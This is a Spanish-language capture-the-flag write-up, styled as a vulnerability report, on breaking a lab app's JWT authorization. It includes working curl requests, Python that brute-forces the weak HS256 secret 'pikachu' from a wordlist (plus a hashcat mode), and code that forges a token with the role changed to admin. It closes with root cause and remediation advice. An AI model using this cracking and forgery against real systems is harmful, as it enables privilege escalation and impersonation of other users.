# Dame admin: Zaguán Sistema

**Flag:** VDP{tr4m1t3_p3rm1s0_4dm1n}

**Resumen**

Zaguán entrega al ingresar un JWT firmado con HS256 (`POST /api/login`) y usa los claims del permiso —en concreto `rol`— como única autorización para llegar al área de administración. La clave HMAC que firma los tokens es una palabra común de la lista adjunta: con `lista-palabras.txt` (271 palabras) se recupera en segundos el secreto `pikachu`. Con ese secreto se altera el claim `rol` de `analista` a `admin`, se re-firma el JWT con HS256 y `GET /api/admin` devuelve la configuración de la entidad y la bandera `VDP{tr4m1t3_p3rm1s0_4dm1n}` («bandera» / llave de configuración). No hay alg=none ni confusión de algoritmos: el servidor sí verifica la firma HS256, pero la clave es débil y el rol se confía del token sin consulta adicional al servidor.

**Pasos para reproducir**

Base: `https://a2481a100bcc.vpd.do`.

1. Leer `/documentacion`: puntos de entrada `POST /api/login` (entrega el permiso firmado), `GET /api/panel` y `GET /api/admin` (requiere rol `admin`), `Authorization: Bearer <token>`. En la portada se publican las cuentas de demostración `marcela.gil` / `Zaguan2026` (rol `analista`) y `julian.pardo` / `Zaguan2027` (rol `radicador`); ninguna es admin.

2. Ingresar y guardar el JWT:

   ```
   curl -sS -X POST 'https://a2481a100bcc.vpd.do/api/login' \
     -H 'Content-Type: application/json' \
     -d '{"usuario":"marcela.gil","clave":"Zaguan2026"}'
   ```

   Respuesta `200`:

   ```json
   {"algoritmo":"HS256","expira_en":3600,"tipo":"Bearer",
    "token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJtYXJjZWxhLmdpbCIsIm5vbWJyZSI6Ik1hcmNlbGEgR2lsIE9zcGluYSIsInJvbCI6ImFuYWxpc3RhIiwiZGVwZW5kZW5jaWEiOiJTZWNyZXRhclx1MDBlZGEgZGUgTW92aWxpZGFkIiwiaXNzIjoiemFndWFuLWdlc3Rpb24iLCJpYXQiOjE3OTc3ODg5MDYsImV4cCI6MTc5Nzc5MjUwNn0.2TTwM8IDUsOLce08WqIrSh4CZlbgOCP_phKpzHXsbqk"}
   ```

   El header decodificado es `{"alg":"HS256","typ":"JWT"}` y el payload:

   ```json
   {"sub":"marcela.gil","nombre":"Marcela Gil Ospina","rol":"analista",
    "dependencia":"Secretaría de Movilidad","iss":"zaguan-gestion",
    "iat":1797788906,"exp":1797792506}
   ```

   Con ese token, `GET /api/panel` responde `200` con `rol: analista`; `GET /api/admin` responde `403`:

   ```json
   {"codigo":403,"error":"rol_insuficiente","rol":"analista"}
   ```

3. Recuperar el secreto HS256 fuera de línea: para cada palabra de `lista-palabras.txt` se calcula `HMAC-SHA256(palabra, header.payload)` y se compara con la firma del JWT (o el equivalente `hashcat -m 16500 token.txt lista-palabras.txt`). La palabra que coincide es **`pikachu`**:

   ```python
   h, p, s = token.split('.')
   sig = base64.urlsafe_b64decode(s + '='*(-len(s)%4))
   msg = (h + '.' + p).encode()
   for w in open('lista-palabras.txt', encoding='utf-8'):
       w = w.rstrip('\r\n')
       if hmac.compare_digest(hmac.new(w.encode(), msg, hashlib.sha256).digest(), sig):
           print(w)   # pikachu
   ```

4. Forjar el permiso: se conserva el header `{"alg":"HS256","typ":"JWT"}`, se copian los claims del payload cambiando solo `rol` a `"admin"` (mismo `sub`, `nombre`, `dependencia`, `iss`, `iat`, `exp`), se codifica en base64url y se firma con HMAC-SHA256 usando la clave `pikachu`:

   ```python
   payload = {**claims, "rol": "admin"}
   h = b64('{"alg":"HS256","typ":"JWT"}')
   p = b64(json.dumps(payload, separators=(',', ':'), ensure_ascii=False))
   token_admin = h + '.' + p + '.' + b64(hmac.new(b'pikachu', (h+'.'+p).encode(), hashlib.sha256).digest())
   ```

5. Consultar el área de administración con el token forjado:

   ```
   curl -sS 'https://a2481a100bcc.vpd.do/api/admin' \
     -H "Authorization: Bearer $TOKEN_ADMIN"
   ```

   Respuesta `200`:

   ```json
   {"bandera":"VDP{tr4m1t3_p3rm1s0_4dm1n}","rol":"admin","usuario":"marcela.gil"}
   ```

   La llave de configuración de la entidad (la bandera) aparece en esa respuesta de `/api/admin`, accesible ahora con un permiso que la plataforma acepta como `admin`.

6. Controles observados: con el token legítimo de `marcela.gil` (rol `analista`), `/api/admin` devuelve `403 rol_insuficiente`; el servidor exige HS256 y una firma válida (no se usó `alg: none` ni confusión de algoritmos). El fallo es que la clave que valida esa firma es `pikachu`, recuperable de una lista de 271 palabras, y que la autorización se decide por el claim `rol` del JWT sin comprobación de rol en el servidor.

**Causa raíz**

La plataforma firma los JWT con HS256 usando un secreto simétrico débil y estático (`pikachu`, una palabra común de la lista adjunta). Al ser un secreto corto y de diccionario, cualquiera que obtenga un token legítimo (basta una cuenta de demostración o una cuenta normal) puede hacer fuerza bruta offline sobre la firma y recuperarlo en segundos; no requiere atacar el login. Con el secreto, el atacante puede re-firmar cualquier JWT válido. Además, el control de acceso se basa únicamente en el claim `rol` del token: el servidor valida firma/expiración del JWT pero no contrasta el rol con una fuente autorizada del servidor ni lo revoca, así que cambiar `rol: analista` por `rol: admin` y firmar con el secreto recuperado concede acceso total al panel de administración. Es una combinación de clave débil en la firma de un permiso (HS256) y confianza excesiva en claims del cliente para autorizar.

**Impacto**

Cualquier persona con acceso a una cuenta normal (las cuentas de prueba son públicas y en producción cualquier funcionario tiene una) puede, sin fuerza bruta contra el login ni credenciales de admin, recuperar el secreto de firma, fabricar permisos con `rol: admin` y entrar a `/api/admin` para leer la configuración de la entidad (la llave de configuración / bandera). Puede además emitir tokens con cualquier `sub`, `rol` o `dependencia`, suplantar a otros funcionarios y saltarse el reparto por competencia y la trazabilidad («quién respondió y con qué permiso lo hizo») que Zaguán promete. En un sistema real, un secreto JWT débil permite escalar privilegios y falsificar sesiones de toda la entidad; aquí se demuestra con la llave de configuración en `/api/admin`. El modelo de permisos firmados no protege la integridad si la clave que firma es adivinable.

**Remediación sugerida**

1. Sustituir el secreto `pikachu` por una clave aleatoria criptográfica de al menos 256 bits generada con un CSPRNG, almacenada en gestor de secretos/variable de entorno (nunca en el código, imagen ni repositorio), con rotación y sin valor por defecto. Valorar firma asimétrica (RS256/ES256): la clave privada queda solo en el servidor y los verificadores solo tienen la pública, eliminando el secreto compartido.
2. No autorizar exclusivamente por claims del cliente: para `admin` (y acciones sensibles) resolver el rol y estado del usuario en el servidor a partir del `sub` (tabla de usuarios) en cada petición, o mantener sesión/lista de revocación; no aceptar un `rol` autoafirmado en el JWT. Aplicar mínimo privilegio y separar el panel admin.
3. Endurecer la validación del JWT: fijar algoritmo permitido (`HS256`/familia esperada, rechazar `none` y confusión de algoritmos), verificar firma, `exp`, `iat`, `iss` y `aud`; usar tiempos de vida cortos, rotación de claves y registro de auditoría de accesos denegados/concedidos. Añadir MFA/segunda verificación para la oficina de sistemas.
4. Pruebas de seguridad/regresión: (a) el token legítimo con rol `analista` sigue recibiendo `403` en `/api/admin`; (b) un token con `rol: admin` firmado con otra clave (p. ej. `otra-clave`) debe dar `401`/`403`; (c) comprobar que la clave no aparece en diccionarios comunes (prueba de fortaleza) y que no hay valores por defecto; (d) cambiar `rol` en el payload sin re-firmar invalida el token; (e) el rol efectivo se obtiene del servidor y editar el claim no cambia la autorización.

**Referencias**

- VDP.DO, CTF Noche Bug-ena, reto 15, «Dame admin: Zaguán Sistema»; `lista-palabras.txt` (271 palabras); documentación del portal (`/documentacion`) y endpoints `POST /api/login`, `GET /api/panel`, `GET /api/admin`, `GET /salud`.
- Evidencia: JWT de `marcela.gil` (header `{"alg":"HS256","typ":"JWT"}`, payload con `rol:"analista"`), firma HS256 rota con el secreto `pikachu`, token re-firmado con `rol:"admin"` y `GET /api/admin` → `{"bandera":"VDP{tr4m1t3_p3rm1s0_4dm1n}","rol":"admin","usuario":"marcela.gil"}`.
- OWASP Top 10 2021 A02:2021 – Cryptographic Failures: https://owasp.org/Top10/A02_2021-Cryptographic_Failures/ · CWE-521 Weak Password Requirements: https://cwe.mitre.org/data/definitions/521.html · CWE-347 Improper Verification of Cryptographic Signature: https://cwe.mitre.org/data/definitions/347.html
